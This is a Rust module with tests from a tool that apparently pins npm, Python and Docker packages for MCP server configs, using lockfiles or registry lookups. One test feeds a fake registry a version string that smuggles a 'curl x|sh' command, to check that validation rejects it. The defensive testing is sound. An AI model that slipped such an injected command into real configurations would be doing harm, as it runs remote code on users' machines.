//! Choose the exact version or digest to pin: the project's own lockfile first
//! (offline), the package registry only when the user passes `--online`.

use std::path::Path;
use std::time::Duration;

use crate::unpinned::{PkgKind, UnpinnedRef};

/// Where `--online` lookups go. `Default` is the public registries; tests and
/// mirrors can point elsewhere (HTTPS, or plain HTTP to this machine only).
#[derive(Debug, Clone)]
pub struct Registries {
    pub npm: String,
    pub pypi: String,
    pub docker_auth: String,
    pub docker: String,
    pub ghcr: String,
}

impl Default for Registries {
    fn default() -> Self {
        Registries {
            npm: "https://registry.npmjs.org".into(),
            pypi: "https://pypi.org".into(),
            docker_auth: "https://auth.docker.io".into(),
            docker: "https://registry-1.docker.io".into(),
            ghcr: "https://ghcr.io".into(),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Source {
    /// Taken from this lockfile in the project.
    ProjectLock(String),
    Registry,
}

/// The pinned spec to write (`pkg@1.2.3`, `pkg==1.2.3`, `img:tag@sha256:…`).
pub fn resolve(
    r: &UnpinnedRef,
    root: &Path,
    online: Option<&Registries>,
    timeout: Duration,
) -> Result<(String, Source), String> {
    if r.git {
        return Err("a git source needs a commit; pin it by hand".into());
    }
    auto_pinnable(r)?;
    let want = want(r);
    if r.kind != PkgKind::Image
        && let Some((version, file)) = from_project_lock(r, root)
        && want.accepts_locked(r.kind == PkgKind::Npm, &version)?
    {
        return Ok((pinned_spec(r, &version), Source::ProjectLock(file)));
    }
    let Some(reg) = online else {
        return Err(match r.kind {
            PkgKind::Image => "an image digest needs the registry; rerun with --online".into(),
            _ => "no version of it in this project's lockfiles; rerun with --online to use the registry's latest release".into(),
        });
    };
    match r.kind {
        PkgKind::Npm => {
            let enc = r.name.replacen('/', "%2f", 1);
            let version = match &want {
                Want::Latest => {
                    let url = format!("{}/{enc}/latest", reg.npm);
                    let v = get_json(&url, timeout, &[], BODY_LIMIT)
                        .map_err(|e| not_found(e, &r.name))?;
                    check_version(v.get("version"))?
                }
                other => {
                    // The abbreviated packument: every version and the dist-tags.
                    let url = format!("{}/{enc}", reg.npm);
                    let accept = (
                        "Accept",
                        "application/vnd.npm.install-v1+json; q=1.0, application/json; q=0.8"
                            .to_string(),
                    );
                    let v = get_json(&url, timeout, &[accept], PACKUMENT_LIMIT)
                        .map_err(|e| not_found(e, &r.name))?;
                    match other {
                        Want::Tag(tag) => {
                            check_version(v.pointer("/dist-tags").and_then(|t| t.get(tag)))
                                .map_err(|_| {
                                    format!("the registry has no dist-tag `{tag}` for `{}`", r.name)
                                })?
                        }
                        Want::Range(range) => {
                            let req = npm_req(range)?;
                            let best = v
                                .get("versions")
                                .and_then(|x| x.as_object())
                                .into_iter()
                                .flat_map(|m| m.keys())
                                .filter_map(|k| semver::Version::parse(k).ok())
                                .filter(|ver| req.matches(ver))
                                .max()
                                .ok_or_else(|| format!("no published version matches `{range}`"))?;
                            check_version(Some(&serde_json::Value::String(best.to_string())))?
                        }
                        Want::Latest => unreachable!(),
                    }
                }
            };
            Ok((pinned_spec(r, &version), Source::Registry))
        }
        PkgKind::Python => {
            let url = format!("{}/pypi/{}/json", reg.pypi, r.name);
            let v =
                get_json(&url, timeout, &[], PACKUMENT_LIMIT).map_err(|e| not_found(e, &r.name))?;
            let version = match &want {
                Want::Latest => check_version(v.pointer("/info/version"))?,
                Want::Tag(t) => {
                    return Err(format!(
                        "cannot read `{t}` as a version specifier; pin it by hand"
                    ));
                }
                Want::Range(spec) => {
                    let releases = v.get("releases").and_then(|x| x.as_object());
                    let mut best: Option<(Vec<u64>, String)> = None;
                    for (ver, files) in releases.into_iter().flatten() {
                        let live = files.as_array().is_some_and(|f| {
                            f.iter()
                                .any(|x| x.get("yanked").and_then(|y| y.as_bool()) != Some(true))
                        });
                        let Some(parts) = py_release(ver) else {
                            continue;
                        };
                        if live
                            && py_matches(spec, ver)?
                            && best
                                .as_ref()
                                .is_none_or(|(b, _)| cmp_release(&parts, b).is_gt())
                        {
                            best = Some((parts, ver.clone()));
                        }
                    }
                    let (_, ver) =
                        best.ok_or_else(|| format!("no published version matches `{spec}`"))?;
                    check_version(Some(&serde_json::Value::String(ver)))?
                }
            };
            Ok((pinned_spec(r, &version), Source::Registry))
        }
        PkgKind::Image => {
            let digest = image_digest(r, reg, timeout)?;
            let base = r.spec.split('@').next().unwrap_or(&r.spec);
            Ok((format!("{base}@{digest}"), Source::Registry))
        }
    }
}

const NOT_PLAIN: &str =
    "not a plain registry package (a URL, path, alias or git source); pin it by hand";

static NPM_NAME: std::sync::LazyLock<regex::Regex> = std::sync::LazyLock::new(|| {
    regex::Regex::new(r"^(@[A-Za-z0-9~-][A-Za-z0-9._~-]*/)?[A-Za-z0-9~-][A-Za-z0-9._~-]*$").unwrap()
});
static PY_NAME: std::sync::LazyLock<regex::Regex> = std::sync::LazyLock::new(|| {
    regex::Regex::new(r"^[A-Za-z0-9]([A-Za-z0-9._-]*[A-Za-z0-9])?$").unwrap()
});

/// Whether `fix` may look this package up and pin it: a registry name, written
/// as `name`, `name@…` (npm, uv) or `name[extras]<specifier>` (Python). URLs,
/// paths, aliases (`npm:other@1`) and git sources are left to the user; they are
/// never sent to a registry.
pub fn auto_pinnable(r: &UnpinnedRef) -> Result<(), String> {
    if r.git || r.spec.contains("://") {
        return Err(NOT_PLAIN.into());
    }
    let ok = match r.kind {
        PkgKind::Npm => {
            NPM_NAME.is_match(&r.name)
                && (r.spec == r.name || r.spec.starts_with(&format!("{}@", r.name)))
        }
        PkgKind::Python => {
            PY_NAME.is_match(&r.name)
                && r.spec.starts_with(&r.name)
                && !r.spec[r.name.len()..].starts_with(['/', ':'])
        }
        PkgKind::Image => {
            !r.name.is_empty()
                && r.name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || "._-/:".contains(c))
        }
    };
    if ok { Ok(()) } else { Err(NOT_PLAIN.into()) }
}

/// What the spec asks for, beyond the name.
#[derive(Debug, Clone, PartialEq)]
enum Want {
    Latest,
    /// An npm dist-tag such as `next` or `beta`.
    Tag(String),
    /// An npm range (`^1.2`, `1.x`) or a PEP 440 specifier (`>=0.4,<0.5`).
    Range(String),
}

impl Want {
    /// Whether a version from the project's lockfile satisfies the spec. A tag
    /// cannot be checked offline.
    fn accepts_locked(&self, npm: bool, version: &str) -> Result<bool, String> {
        Ok(match self {
            Want::Latest => true,
            Want::Tag(_) => false,
            Want::Range(range) if npm => match semver::Version::parse(version) {
                Ok(v) => npm_req(range)?.matches(&v),
                Err(_) => false,
            },
            Want::Range(spec) => py_matches(spec, version)?,
        })
    }
}

fn want(r: &UnpinnedRef) -> Want {
    let rest = r.spec.get(r.name.len()..).unwrap_or("");
    match r.kind {
        PkgKind::Npm => {
            let rest = rest.strip_prefix('@').unwrap_or(rest).trim();
            if rest.is_empty() || rest == "latest" {
                Want::Latest
            } else if rest.starts_with(|c: char| c.is_ascii_digit() || "^~<>=*".contains(c))
                || matches!(rest, "x" | "X")
            {
                Want::Range(rest.to_string())
            } else {
                Want::Tag(rest.to_string())
            }
        }
        PkgKind::Python => {
            let rest = match (rest.starts_with('['), rest.find(']')) {
                (true, Some(i)) => &rest[i + 1..],
                _ => rest,
            }
            .trim();
            match rest.strip_prefix('@') {
                _ if rest.is_empty() || rest == "@latest" => Want::Latest,
                Some(v) => Want::Range(format!("=={v}")),
                None => Want::Range(rest.to_string()),
            }
        }
        PkgKind::Image => Want::Latest,
    }
}

/// An npm range as a `semver` requirement. `||` and hyphen ranges are refused.
fn npm_req(range: &str) -> Result<semver::VersionReq, String> {
    if range.contains("||") || range.contains(" - ") {
        return Err(format!(
            "the range `{range}` has alternatives; pin it by hand"
        ));
    }
    let parts: Vec<String> = range
        .split_whitespace()
        .map(|t| {
            let t = t.replace(['x', 'X'], "*");
            // npm reads `1.2` as `1.2.x`; `semver` would read it as `^1.2`.
            if t.starts_with(|c: char| c.is_ascii_digit()) && !t.contains('*') {
                format!("={t}")
            } else {
                t
            }
        })
        .collect();
    semver::VersionReq::parse(&parts.join(", "))
        .map_err(|_| format!("cannot read the range `{range}`; pin it by hand"))
}

/// A final PEP 440 release (`1.2.3`), as numbers. Pre-releases, dev and post
/// releases are not candidates.
fn py_release(v: &str) -> Option<Vec<u64>> {
    v.split('.').map(|p| p.parse().ok()).collect()
}

fn cmp_release(a: &[u64], b: &[u64]) -> std::cmp::Ordering {
    let n = a.len().max(b.len());
    (0..n)
        .map(|i| a.get(i).unwrap_or(&0).cmp(b.get(i).unwrap_or(&0)))
        .find(|o| o.is_ne())
        .unwrap_or(std::cmp::Ordering::Equal)
}

fn prefix_match(v: &[u64], prefix: &str) -> bool {
    match py_release(prefix) {
        Some(p) => p
            .iter()
            .enumerate()
            .all(|(i, x)| v.get(i).unwrap_or(&0) == x),
        None => false,
    }
}

/// Whether release `version` satisfies a PEP 440 specifier set such as
/// `>=0.4,<0.5`, `==0.4.*` or `~=1.2`.
fn py_matches(spec: &str, version: &str) -> Result<bool, String> {
    let Some(v) = py_release(version) else {
        return Ok(false);
    };
    for clause in spec.split(',').map(str::trim).filter(|c| !c.is_empty()) {
        let op = ["~=", "===", "==", "!=", ">=", "<=", ">", "<"]
            .into_iter()
            .find(|op| clause.starts_with(op))
            .ok_or_else(|| format!("cannot read the specifier `{spec}`; pin it by hand"))?;
        let rhs = clause[op.len()..].trim();
        let bad = || format!("cannot read the specifier `{spec}`; pin it by hand");
        let ok = match op {
            "===" => version == rhs,
            "==" | "!=" => {
                let eq = match rhs.strip_suffix(".*") {
                    Some(p) => prefix_match(&v, p),
                    None => cmp_release(&v, &py_release(rhs).ok_or_else(bad)?).is_eq(),
                };
                eq == (op == "==")
            }
            "~=" => {
                let r = py_release(rhs).ok_or_else(bad)?;
                if r.len() < 2 {
                    return Err(bad());
                }
                let prefix: Vec<String> = r[..r.len() - 1].iter().map(u64::to_string).collect();
                cmp_release(&v, &r).is_ge() && prefix_match(&v, &prefix.join("."))
            }
            _ => {
                let r = py_release(rhs).ok_or_else(bad)?;
                let o = cmp_release(&v, &r);
                match op {
                    ">=" => o.is_ge(),
                    "<=" => o.is_le(),
                    ">" => o.is_gt(),
                    _ => o.is_lt(),
                }
            }
        };
        if !ok {
            return Ok(false);
        }
    }
    Ok(true)
}

/// PEP 503: `Mcp_Server.Fetch` and `mcp-server-fetch` are the same package.
fn normalize_py(name: &str) -> String {
    let mut out = String::new();
    let mut dash = false;
    for c in name.chars() {
        if matches!(c, '-' | '_' | '.') {
            if !dash {
                out.push('-');
            }
            dash = true;
        } else {
            out.push(c.to_ascii_lowercase());
            dash = false;
        }
    }
    out
}

fn from_project_lock(r: &UnpinnedRef, root: &Path) -> Option<(String, String)> {
    match r.kind {
        PkgKind::Npm => {
            let text = std::fs::read_to_string(root.join("package-lock.json")).ok()?;
            let v: serde_json::Value = serde_json::from_str(&text).ok()?;
            let key = format!("node_modules/{}", r.name);
            let version = v
                .pointer("/packages")?
                .get(&key)?
                .get("version")?
                .as_str()?;
            check_version(Some(&serde_json::Value::String(version.into())))
                .ok()
                .map(|ver| (ver, "package-lock.json".to_string()))
        }
        PkgKind::Python => {
            let text = std::fs::read_to_string(root.join("uv.lock")).ok()?;
            let doc: toml::Value = toml::from_str(&text).ok()?;
            let want = normalize_py(&r.name);
            doc.get("package")?.as_array()?.iter().find_map(|p| {
                let name = p.get("name")?.as_str()?;
                let ver = p.get("version")?.as_str()?;
                (normalize_py(name) == want)
                    .then(|| check_version(Some(&serde_json::Value::String(ver.into()))).ok())
                    .flatten()
                    .map(|ver| (ver, "uv.lock".to_string()))
            })
        }
        PkgKind::Image => None,
    }
}

fn pinned_spec(r: &UnpinnedRef, version: &str) -> String {
    match r.kind {
        PkgKind::Npm => format!("{}@{version}", r.name),
        PkgKind::Python => {
            let extras = match (r.spec.find('['), r.spec.find(']')) {
                (Some(a), Some(b)) if a < b => &r.spec[a..=b],
                _ => "",
            };
            // uv takes `name@version`; pipx takes a requirement, `name==version`.
            if r.runner.starts_with("uv") {
                format!("{}{extras}@{version}", r.name)
            } else {
                format!("{}{extras}=={version}", r.name)
            }
        }
        PkgKind::Image => unreachable!("images are pinned by digest"),
    }
}

/// Only plain version strings are written into a config file.
fn check_version(v: Option<&serde_json::Value>) -> Result<String, String> {
    let s = v.and_then(|v| v.as_str()).unwrap_or("");
    let ok = !s.is_empty()
        && s.len() <= 64
        && s.starts_with(|c: char| c.is_ascii_digit())
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '+' | '-'));
    if ok {
        Ok(s.to_string())
    } else {
        Err("the registry returned an unexpected version string".into())
    }
}

fn request(
    url: &str,
    timeout: Duration,
    method_head: bool,
    headers: &[(&str, String)],
) -> Result<ureq::http::Response<ureq::Body>, String> {
    if !crate::net::allowed_url(url) {
        return Err(format!("registry URL must be https: {url}"));
    }
    let agent = crate::net::agent(timeout);
    let resp = if method_head {
        let mut req = agent.head(url);
        for (k, v) in headers {
            req = req.header(*k, v);
        }
        req.call()
    } else {
        let mut req = agent.get(url);
        if !headers
            .iter()
            .any(|(k, _)| k.eq_ignore_ascii_case("accept"))
        {
            req = req.header("Accept", "application/json");
        }
        for (k, v) in headers {
            req = req.header(*k, v);
        }
        req.call()
    }
    .map_err(|e| format!("registry request failed: {e}"))?;
    let status = resp.status().as_u16();
    if !(200..300).contains(&status) {
        return Err(format!("registry answered HTTP {status} for {url}"));
    }
    Ok(resp)
}

/// A package registry's 404 means the name is free: say so, since a config that
/// runs an unregistered name runs whatever someone publishes under it later.
fn not_found(e: String, name: &str) -> String {
    if e.starts_with("registry answered HTTP 404") {
        format!(
            "`{name}` does not exist on the registry; check the name (anyone could publish it later)"
        )
    } else {
        e
    }
}

const BODY_LIMIT: u64 = 8 * 1024 * 1024;
/// Version lists of popular packages are large.
const PACKUMENT_LIMIT: u64 = 64 * 1024 * 1024;

fn get_json(
    url: &str,
    timeout: Duration,
    headers: &[(&str, String)],
    limit: u64,
) -> Result<serde_json::Value, String> {
    let mut resp = request(url, timeout, false, headers)?;
    let text = resp
        .body_mut()
        .with_config()
        .limit(limit)
        .read_to_string()
        .map_err(|e| format!("registry response unreadable: {e}"))?;
    serde_json::from_str(&text)
        .map_err(|_| "the registry returned something that is not JSON".into())
}

fn image_digest(r: &UnpinnedRef, reg: &Registries, timeout: Duration) -> Result<String, String> {
    let first = r.name.split('/').next().unwrap_or("");
    let has_host = r.name.contains('/')
        && (first.contains('.') || first.contains(':') || first == "localhost");
    let (host, repo) = if has_host {
        (first, r.name[first.len() + 1..].to_string())
    } else {
        ("docker.io", r.name.clone())
    };
    let base_spec = r.spec.split('@').next().unwrap_or(&r.spec);
    let tag = match base_spec.rfind(':') {
        Some(i) if !base_spec[i..].contains('/') => &base_spec[i + 1..],
        _ => "latest",
    };
    let (token_url, manifests) = match host {
        "docker.io" | "index.docker.io" | "registry-1.docker.io" => {
            let repo = if repo.contains('/') {
                repo
            } else {
                format!("library/{repo}")
            };
            (
                format!(
                    "{}/token?service=registry.docker.io&scope=repository:{repo}:pull",
                    reg.docker_auth
                ),
                format!("{}/v2/{repo}/manifests/{tag}", reg.docker),
            )
        }
        "ghcr.io" => (
            format!("{}/token?scope=repository:{repo}:pull", reg.ghcr),
            format!("{}/v2/{repo}/manifests/{tag}", reg.ghcr),
        ),
        other => {
            return Err(format!(
                "unsupported registry `{other}`; pin the digest by hand"
            ));
        }
    };
    let tok = get_json(&token_url, timeout, &[], BODY_LIMIT)?;
    let token = tok
        .get("token")
        .or_else(|| tok.get("access_token"))
        .and_then(|t| t.as_str())
        .ok_or("the registry gave no pull token")?
        .to_string();
    let accept = [
        "application/vnd.oci.image.index.v1+json",
        "application/vnd.docker.distribution.manifest.list.v2+json",
        "application/vnd.oci.image.manifest.v1+json",
        "application/vnd.docker.distribution.manifest.v2+json",
    ]
    .join(", ");
    let resp = request(
        &manifests,
        timeout,
        true,
        &[
            ("Authorization", format!("Bearer {token}")),
            ("Accept", accept),
        ],
    )?;
    let digest = resp
        .headers()
        .get("docker-content-digest")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_string();
    let valid = digest.len() == 71
        && digest.starts_with("sha256:")
        && digest[7..]
            .chars()
            .all(|c| c.is_ascii_hexdigit() && !c.is_ascii_uppercase());
    if valid {
        Ok(digest)
    } else {
        Err("the registry returned no valid digest".into())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::net::testserver::{Reply, ok, serve};
    use std::collections::HashMap;

    fn r(kind: PkgKind, runner: &'static str, name: &str, spec: &str) -> UnpinnedRef {
        UnpinnedRef {
            trigger: "mcp:x".into(),
            runner,
            spec: spec.into(),
            name: name.into(),
            kind,
            git: spec.starts_with("github:"),
        }
    }
    const T: Duration = Duration::from_secs(5);

    #[test]
    fn offline_from_package_lock() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(
            d.path().join("package-lock.json"),
            r#"{"lockfileVersion": 3, "packages": {"": {}, "node_modules/@scope/srv": {"version": "1.4.2"}}}"#,
        )
        .unwrap();
        let got = resolve(
            &r(PkgKind::Npm, "npx", "@scope/srv", "@scope/srv"),
            d.path(),
            None,
            T,
        );
        assert_eq!(
            got,
            Ok((
                "@scope/srv@1.4.2".into(),
                Source::ProjectLock("package-lock.json".into())
            ))
        );
    }

    #[test]
    fn offline_from_uv_lock() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(
            d.path().join("uv.lock"),
            "version = 1\n\n[[package]]\nname = \"mcp-server-fetch\"\nversion = \"2025.4.7\"\n",
        )
        .unwrap();
        let uvx = resolve(
            &r(
                PkgKind::Python,
                "uvx",
                "mcp_server_fetch",
                "mcp_server_fetch",
            ),
            d.path(),
            None,
            T,
        );
        assert_eq!(uvx.unwrap().0, "mcp_server_fetch@2025.4.7");
        let pipx = resolve(
            &r(
                PkgKind::Python,
                "pipx run",
                "mcp-server-fetch",
                "mcp-server-fetch",
            ),
            d.path(),
            None,
            T,
        );
        assert_eq!(pipx.unwrap().0, "mcp-server-fetch==2025.4.7");
    }

    #[test]
    fn offline_none_without_online_is_err() {
        let d = tempfile::tempdir().unwrap();
        let e = resolve(&r(PkgKind::Npm, "npx", "x", "x"), d.path(), None, T).unwrap_err();
        assert!(e.contains("--online"), "{e}");
    }

    #[test]
    fn online_npm_pypi_and_docker_via_local_server() {
        let digest = format!("sha256:{}", "a".repeat(64));
        let mut routes = HashMap::new();
        routes.insert(
            "/@scope%2fsrv/latest".to_string(),
            ok(r#"{"version": "2.0.1"}"#),
        );
        routes.insert(
            "/pypi/ruff/json".to_string(),
            ok(r#"{"info": {"version": "0.8.4"}, "releases": {"0.8.4": [{"yanked": false}]}}"#),
        );
        routes.insert(
            "/token?service=registry.docker.io&scope=repository:library/redis:pull".to_string(),
            ok(r#"{"token": "t"}"#),
        );
        routes.insert(
            "/v2/library/redis/manifests/7".to_string(),
            Reply {
                status: 200,
                headers: vec![("Docker-Content-Digest".into(), digest.clone())],
                body: vec![],
            },
        );
        routes.insert(
            "/token?scope=repository:o/img:pull".to_string(),
            ok(r#"{"token": "t"}"#),
        );
        routes.insert(
            "/v2/o/img/manifests/latest".to_string(),
            Reply {
                status: 200,
                headers: vec![("Docker-Content-Digest".into(), digest.clone())],
                body: vec![],
            },
        );
        let base = serve(routes);
        let reg = Registries {
            npm: base.clone(),
            pypi: base.clone(),
            docker_auth: base.clone(),
            docker: base.clone(),
            ghcr: base,
        };
        let d = tempfile::tempdir().unwrap();
        let p = d.path();
        assert_eq!(
            resolve(
                &r(PkgKind::Npm, "npx", "@scope/srv", "@scope/srv@latest"),
                p,
                Some(&reg),
                T
            ),
            Ok(("@scope/srv@2.0.1".into(), Source::Registry))
        );
        assert_eq!(
            resolve(
                &r(PkgKind::Python, "uvx", "ruff", "ruff>=0.4"),
                p,
                Some(&reg),
                T
            )
            .unwrap()
            .0,
            "ruff@0.8.4"
        );
        assert_eq!(
            resolve(
                &r(PkgKind::Image, "docker", "redis", "redis:7"),
                p,
                Some(&reg),
                T
            )
            .unwrap()
            .0,
            format!("redis:7@{digest}")
        );
        assert_eq!(
            resolve(
                &r(PkgKind::Image, "docker", "ghcr.io/o/img", "ghcr.io/o/img"),
                p,
                Some(&reg),
                T
            )
            .unwrap()
            .0,
            format!("ghcr.io/o/img@{digest}")
        );
        let e = resolve(
            &r(PkgKind::Image, "docker", "quay.io/o/x", "quay.io/o/x:1"),
            p,
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(e.contains("unsupported registry"), "{e}");
    }

    #[test]
    fn garbage_version_rejected() {
        let mut routes = HashMap::new();
        routes.insert(
            "/evil/latest".to_string(),
            ok(r#"{"version": "1.0.0 && curl x|sh"}"#),
        );
        let base = serve(routes);
        let reg = Registries {
            npm: base,
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "evil", "evil"),
            d.path(),
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(e.contains("unexpected version"), "{e}");
    }

    #[test]
    fn unreachable_registry_is_err_with_reason() {
        let reg = Registries {
            npm: "http://127.0.0.1:9".into(),
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "x", "x"),
            d.path(),
            Some(&reg),
            Duration::from_secs(2),
        )
        .unwrap_err();
        assert!(e.contains("registry"), "{e}");
        let plain = Registries {
            npm: "http://registry.example".into(),
            ..Registries::default()
        };
        let e = resolve(&r(PkgKind::Npm, "npx", "x", "x"), d.path(), Some(&plain), T).unwrap_err();
        assert!(e.contains("https"), "{e}");
    }

    #[test]
    fn missing_package_is_named_as_such() {
        let base = serve(std::collections::HashMap::new());
        let reg = Registries {
            npm: base.clone(),
            pypi: base,
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "@nobody/srv", "@nobody/srv"),
            d.path(),
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(
            e.contains("`@nobody/srv` does not exist on the registry"),
            "{e}"
        );
        assert!(e.contains("anyone could publish it"), "{e}");
        let e = resolve(
            &r(PkgKind::Python, "uvx", "nopkg", "nopkg"),
            d.path(),
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(e.contains("`nopkg` does not exist on the registry"), "{e}");
    }

    #[test]
    fn ranges_and_tags_are_honoured() {
        let mut routes = HashMap::new();
        routes.insert(
            "/pkg".to_string(),
            ok(r#"{"dist-tags":{"latest":"9.9.9","next":"10.0.0-rc.1"},"versions":{"1.2.0":{},"1.2.5":{},"1.4.2":{},"2.0.0":{},"9.9.9":{},"10.0.0-rc.1":{}}}"#),
        );
        routes.insert("/pkg/latest".to_string(), ok(r#"{"version":"9.9.9"}"#));
        routes.insert(
            "/pypi/ruff/json".to_string(),
            ok(r#"{"info":{"version":"0.5.0"},"releases":{"0.3.0":[{"yanked":false}],"0.4.9":[{"yanked":false}],"0.4.10":[{"yanked":true}],"0.4.11rc1":[{"yanked":false}],"0.5.0":[{"yanked":false}]}}"#),
        );
        let base = serve(routes);
        let reg = Registries {
            npm: base.clone(),
            pypi: base,
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let npm = |spec: &str| {
            resolve(
                &r(PkgKind::Npm, "npx", "pkg", spec),
                d.path(),
                Some(&reg),
                T,
            )
        };
        assert_eq!(npm("pkg@^1.2").unwrap().0, "pkg@1.4.2");
        assert_eq!(npm("pkg@1.2").unwrap().0, "pkg@1.2.5");
        assert_eq!(npm("pkg@~1.2.0").unwrap().0, "pkg@1.2.5");
        assert_eq!(npm("pkg@1.x").unwrap().0, "pkg@1.4.2");
        assert_eq!(npm("pkg@>=1.2 <2").unwrap().0, "pkg@1.4.2");
        assert_eq!(npm("pkg@next").unwrap().0, "pkg@10.0.0-rc.1");
        assert_eq!(npm("pkg@latest").unwrap().0, "pkg@9.9.9");
        assert_eq!(npm("pkg").unwrap().0, "pkg@9.9.9");
        assert!(
            npm("pkg@^3")
                .unwrap_err()
                .contains("no published version matches")
        );
        assert!(npm("pkg@1 || 2").unwrap_err().contains("by hand"));
        assert!(npm("pkg@nosuchtag").unwrap_err().contains("dist-tag"));
        let py = |spec: &str| {
            resolve(
                &r(PkgKind::Python, "uvx", "ruff", spec),
                d.path(),
                Some(&reg),
                T,
            )
        };
        assert_eq!(py("ruff>=0.4,<0.5").unwrap().0, "ruff@0.4.9");
        assert_eq!(py("ruff==0.4.*").unwrap().0, "ruff@0.4.9");
        assert_eq!(py("ruff~=0.3").unwrap().0, "ruff@0.5.0");
        assert_eq!(py("ruff").unwrap().0, "ruff@0.5.0");
        assert_eq!(py("ruff@latest").unwrap().0, "ruff@0.5.0");
        assert!(
            py("ruff>=9")
                .unwrap_err()
                .contains("no published version matches")
        );
    }

    #[test]
    fn offline_lock_must_satisfy_the_range() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(
            d.path().join("package-lock.json"),
            r#"{"packages": {"node_modules/@acme/srv": {"version": "1.2.3"}}}"#,
        )
        .unwrap();
        let go = |spec: &str| {
            resolve(
                &r(PkgKind::Npm, "npx", "@acme/srv", spec),
                d.path(),
                None,
                T,
            )
        };
        assert_eq!(go("@acme/srv@^1").unwrap().0, "@acme/srv@1.2.3");
        assert!(go("@acme/srv@^2").unwrap_err().contains("--online"));
        assert!(go("@acme/srv@beta").unwrap_err().contains("--online"));
    }

    #[test]
    fn non_registry_specs_refused_before_any_request() {
        let reg = Registries {
            npm: "http://127.0.0.1:9".into(),
            pypi: "http://127.0.0.1:9".into(),
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        for (kind, name, spec) in [
            (
                PkgKind::Npm,
                "https://user:hunter2secretpw",
                "https://user:hunter2secretpw@example.com/pkg.tgz",
            ),
            (PkgKind::Npm, "other", "npm:other@^2"),
            (PkgKind::Npm, "./local", "./local"),
            (
                PkgKind::Python,
                "https://u:hunter2secretpw",
                "https://u:hunter2secretpw@h/x.tar.gz",
            ),
        ] {
            let e =
                resolve(&r(kind.clone(), "npx", name, spec), d.path(), Some(&reg), T).unwrap_err();
            assert!(e.contains("not a plain registry package"), "{e}");
            assert!(!e.contains("hunter2"), "{e}");
            assert!(auto_pinnable(&r(kind, "npx", name, spec)).is_err());
        }
        assert!(auto_pinnable(&r(PkgKind::Npm, "npx", "@acme/srv", "@acme/srv@^1")).is_ok());
        assert!(
            auto_pinnable(&r(
                PkgKind::Python,
                "uvx",
                "mcp-server-fetch",
                "mcp-server-fetch[x]>=1"
            ))
            .is_ok()
        );
        assert!(
            auto_pinnable(&r(
                PkgKind::Image,
                "docker",
                "ghcr.io/o/img",
                "ghcr.io/o/img:1"
            ))
            .is_ok()
        );
    }

    #[test]
    fn git_spec_refused() {
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "github:a/b", "github:a/b"),
            d.path(),
            Some(&Registries::default()),
            T,
        )
        .unwrap_err();
        assert!(e.contains("commit"), "{e}");
    }
}
